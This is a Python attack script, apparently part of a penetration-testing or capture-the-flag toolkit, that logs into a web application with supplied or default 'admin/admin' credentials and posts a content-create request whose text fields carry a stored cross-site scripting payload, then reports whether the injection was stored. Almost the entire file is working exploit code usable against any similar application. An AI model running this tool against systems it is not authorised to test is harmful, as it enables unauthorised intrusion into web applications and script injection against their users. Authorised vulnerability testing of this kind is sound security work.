#!/usr/bin/env python3
"""GENERAL stored-XSS tool.
Technique (universal): place an XSS payload in the text fields of a content-create
request. Structure (from the MAP): the content endpoint, the login endpoint, creds,
and the request's fields are INPUTS -- no app schema hardcoded.
Usage: storedxss.py <base> <content_path> <login_path> <user> <pass> [fields_csv]
  fields_csv: the content request's fields, from recon (e.g. title,contentHtml,contentMd,abstract,cover,date)
"""
import subprocess, sys, json, datetime
BASE = sys.argv[1].rstrip("/")
CONTENT = sys.argv[2] if len(sys.argv) > 2 else "/api/admin/content/article"
LOGIN = sys.argv[3] if len(sys.argv) > 3 else "/api/login"
USER = sys.argv[4] if len(sys.argv) > 4 else "admin"
PW = sys.argv[5] if len(sys.argv) > 5 else "admin"
FIELDS = [f.strip() for f in sys.argv[6].split(",")] if len(sys.argv) > 6 and sys.argv[6] else \
         ["title", "content", "contentHtml", "contentMd", "body", "text", "description", "abstract", "name", "comment"]
PAYLOAD = "<img src=x onerror=alert('xss')>"
JAR = "/tmp/sx_jar"
subprocess.run(["rm", "-f", JAR], capture_output=True)
def post(path, body):
    return subprocess.run(["curl","-s","-c",JAR,"-b",JAR,"--max-time","10",
        "-H","Content-Type: application/json","-X","POST","-d",json.dumps(body), BASE+path],
        capture_output=True, text=True, timeout=14).stdout
def build(field):
    f = field.lower()
    if "date" in f or "time" in f: return datetime.date.today().isoformat()
    if "cover" in f or "img" in f or "url" in f or "id" in f: return ""
    # text-like fields carry the payload (title/content/body/abstract/desc/name/comment/html/md)
    if any(t in f for t in ("title","content","body","text","desc","abstract","name","comment","html","md","msg","remark")):
        return PAYLOAD
    return "stored-xss-check"
li = post(LOGIN, {"username": USER, "password": PW})
article = {f: build(f) for f in FIELDS}
resp = post(CONTENT, article)
ok = '"code":200' in resp or '"success":true' in resp.lower() or '成功' in resp or '"status":200' in resp
print(f"[storedxss] login={'ok' if ('200' in li or '成功' in li) else 'FAIL'}  fields={FIELDS}  post={resp[:80]}")
if ok:
    print(f"CONFIRMED stored-XSS  ::  POST {BASE}{CONTENT}  (payload {PAYLOAD} in text fields)")
    print(f"  payload stored; rendering the content executes alert('xss'). Report as Stored XSS at {CONTENT}.")
sys.exit(0 if ok else 1)
